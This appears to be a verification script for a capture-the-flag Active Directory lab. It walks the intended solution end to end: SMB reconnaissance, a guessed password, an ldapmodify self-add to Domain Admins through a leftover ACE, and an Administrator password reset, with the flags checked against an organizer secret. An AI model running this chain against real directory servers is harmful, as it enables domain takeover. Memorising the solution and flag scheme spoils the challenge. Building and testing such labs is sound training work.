#!/usr/bin/env bash
# verify.sh — proves all 10 flags are reachable, run from the host but
# exercising the guest's own loopback (via SSH) for every step, same
# as every other box in this series. Drives the REAL exploit chain --
# a genuine ldapmodify self-add to Domain Admins using the leftover
# ACE, then a genuine Administrator password reset -- not a shortcut
# around it.
set -euo pipefail
cd "$(dirname "$0")/.."

KEY="keys/ctfbuilder_ed25519"
PORT=2220
HOST="ctfbuilder@127.0.0.1"
SSH_OPTS=(-i "$KEY" -p "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null -o ConnectTimeout=10)
RELEASE_SECRET=$(cat ../organizer/release-secret.txt)
DOMAIN="DOMAINZERO"
BASE_DN="DC=domainzero,DC=local"
MIGRATION_USER="m.osei"
MIGRATION_PASSWORD="MOsei-Welcome-2026!"
DECOY_USER="j.alvarez"
DECOY_PASSWORD="NotTheWeakOne#2026"
NEW_ADMIN_PASSWORD="Domainfall-Takeover-99!"  # chosen here, not a fixed credential the box ships with

SSH() { ssh "${SSH_OPTS[@]}" "$HOST" "$@"; }

check() {
    local n="$1" got="$2"
    local want
    want=$(python3 -c "
import hmac, hashlib
d = hmac.new('$RELEASE_SECRET'.encode(), f'domainzero-legendary-domainfall:$n'.encode(), hashlib.sha256).hexdigest()
print(f'HLC{{{d[:10]}}}')")
    if [ "$got" = "$want" ]; then
        echo "flag $n: OK ($got)"
    else
        echo "flag $n: MISMATCH got='$got' want='$want'" >&2
        exit 1
    fi
}

smb_get() {
    local share="$1" filename="$2" user="${3:-}" password="${4:-}"
    local auth_arg="-N"
    # Single-quoted (not double) so the remote shell preserves the
    # literal backslash in DOMAIN\user and doesn't try to interpret the
    # password's own '!' -- an array-joined -U value here previously
    # lost the backslash entirely when the outer remote shell parsed
    # it unquoted (confirmed directly: \m in an unquoted bash argument
    # just becomes a bare m).
    [ -n "$user" ] && auth_arg="-U '${DOMAIN}\\${user}%${password}'"
    SSH "smbclient //localhost/${share} ${auth_arg} -c 'get ${filename} /tmp/smbget_out'" >/dev/null
    SSH "cat /tmp/smbget_out"
}

ldap_description() {
    local target_cn="$1"
    SSH "LDAPTLS_REQCERT=never ldapsearch -x -H ldaps://localhost -D 'CN=${MIGRATION_USER},CN=Users,${BASE_DN}' -w '${MIGRATION_PASSWORD}' -b '${BASE_DN}' '(cn=${target_cn})' description" \
        | python3 -c "
import sys
lines = sys.stdin.read().splitlines()
unfolded = []
for line in lines:
    if line.startswith(' ') and unfolded:
        unfolded[-1] += line[1:]
    else:
        unfolded.append(line)
for line in unfolded:
    if line.startswith('description:'):
        print(line.split(':', 1)[1].strip())
        break
"
}

SSH "command -v smbclient >/dev/null 2>&1 || sudo apt-get install -y -qq smbclient >/dev/null 2>&1"

echo "== Flag 1-2: guest SMB recon, ending in a password-convention hint =="
WELCOME=$(smb_get "corp-share" "welcome.txt")
F1=$(echo "$WELCOME" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 1 "$F1"
STAFF=$(smb_get "corp-share" "staff-directory.txt")
F2=$(echo "$STAFF" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 2 "$F2"
echo "$STAFF" | grep -q "$MIGRATION_USER" || { echo "staff-directory.txt doesn't mention $MIGRATION_USER" >&2; exit 1; }

echo "== Flag 3: the guessed convention password genuinely authenticates =="
DESC_MIGRATION=$(ldap_description "${MIGRATION_USER}")
F3=$(echo "$DESC_MIGRATION" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 3 "$F3"
echo "$DESC_MIGRATION" | grep -q "Domain Admins" || { echo "m.osei's description doesn't hint at Domain Admins" >&2; exit 1; }

echo "== Flag 4: Domain Admins' own description =="
DESC_DA=$(ldap_description "Domain Admins")
F4=$(echo "$DESC_DA" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 4 "$F4"

echo "== THE real exploit: self-add to Domain Admins via the leftover ACE =="
SELF_ADD_LDIF=$(cat <<EOF
dn: CN=Domain Admins,CN=Users,${BASE_DN}
changetype: modify
add: member
member: CN=${MIGRATION_USER},CN=Users,${BASE_DN}
EOF
)
SSH "cat > /tmp/self_add.ldif" <<< "$SELF_ADD_LDIF"
SSH "LDAPTLS_REQCERT=never ldapmodify -x -H ldaps://localhost -D 'CN=${MIGRATION_USER},CN=Users,${BASE_DN}' -w '${MIGRATION_PASSWORD}' -f /tmp/self_add.ldif"

echo "== Flag 5-6: a share gated by real Samba GROUP membership, proving the self-add took effect =="
BOARDROOM_README=$(smb_get "boardroom-restricted" "readme.txt" "${MIGRATION_USER}" "${MIGRATION_PASSWORD}")
F5=$(echo "$BOARDROOM_README" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 5 "$F5"
NEXT_STEPS=$(smb_get "boardroom-restricted" "next-steps.txt" "${MIGRATION_USER}" "${MIGRATION_PASSWORD}")
F6=$(echo "$NEXT_STEPS" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 6 "$F6"

echo "== Confirming the gate actually gates (a plain domain user can't reach it) =="
DENIED=$(SSH "smbclient //localhost/boardroom-restricted -U '${DOMAIN}\\${DECOY_USER}%${DECOY_PASSWORD}' -c 'get readme.txt /tmp/x' 2>&1" || true)
echo "$DENIED" | grep -q "NT_STATUS_ACCESS_DENIED" || { echo "a non-Domain-Admin decoy user wasn't denied access" >&2; exit 1; }

echo "== THE real payoff: reset Administrator's own password using the new, genuine Domain Admin rights =="
PW_B64=$(python3 -c "import base64; print(base64.b64encode('\"${NEW_ADMIN_PASSWORD}\"'.encode('utf-16-le')).decode())")
RESET_LDIF=$(cat <<EOF
dn: CN=Administrator,CN=Users,${BASE_DN}
changetype: modify
replace: unicodePwd
unicodePwd:: ${PW_B64}
EOF
)
SSH "cat > /tmp/reset_admin.ldif" <<< "$RESET_LDIF"
SSH "LDAPTLS_REQCERT=never ldapmodify -x -H ldaps://localhost -D 'CN=${MIGRATION_USER},CN=Users,${BASE_DN}' -w '${MIGRATION_PASSWORD}' -f /tmp/reset_admin.ldif"

echo "== Flag 7-10: gated specifically to the Administrator account's own identity, proving the reset genuinely worked =="
TAKEOVER=$(smb_get "domain-root" "takeover-confirmed.txt" "Administrator" "${NEW_ADMIN_PASSWORD}")
F7=$(echo "$TAKEOVER" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 7 "$F7"
DECOMMISSION=$(smb_get "domain-root" "decommission-notes.txt" "Administrator" "${NEW_ADMIN_PASSWORD}")
F8=$(echo "$DECOMMISSION" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 8 "$F8"
CLEANUP=$(smb_get "domain-root" "cleanup-todo.txt" "Administrator" "${NEW_ADMIN_PASSWORD}")
F9=$(echo "$CLEANUP" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 9 "$F9"
ROOT=$(smb_get "domain-root" "root.txt" "Administrator" "${NEW_ADMIN_PASSWORD}")
F10=$(echo "$ROOT" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 10 "$F10"

echo "== Confirming the gate actually gates (a Domain Admin who isn't Administrator specifically still can't reach it) =="
DENIED2=$(SSH "smbclient //localhost/domain-root -U '${DOMAIN}\\${MIGRATION_USER}%${MIGRATION_PASSWORD}' -c 'get root.txt /tmp/x' 2>&1" || true)
echo "$DENIED2" | grep -q "NT_STATUS_ACCESS_DENIED" || { echo "m.osei (Domain Admin, not Administrator) wasn't denied access to domain-root" >&2; exit 1; }

echo
echo "All 10 flags verified end-to-end."
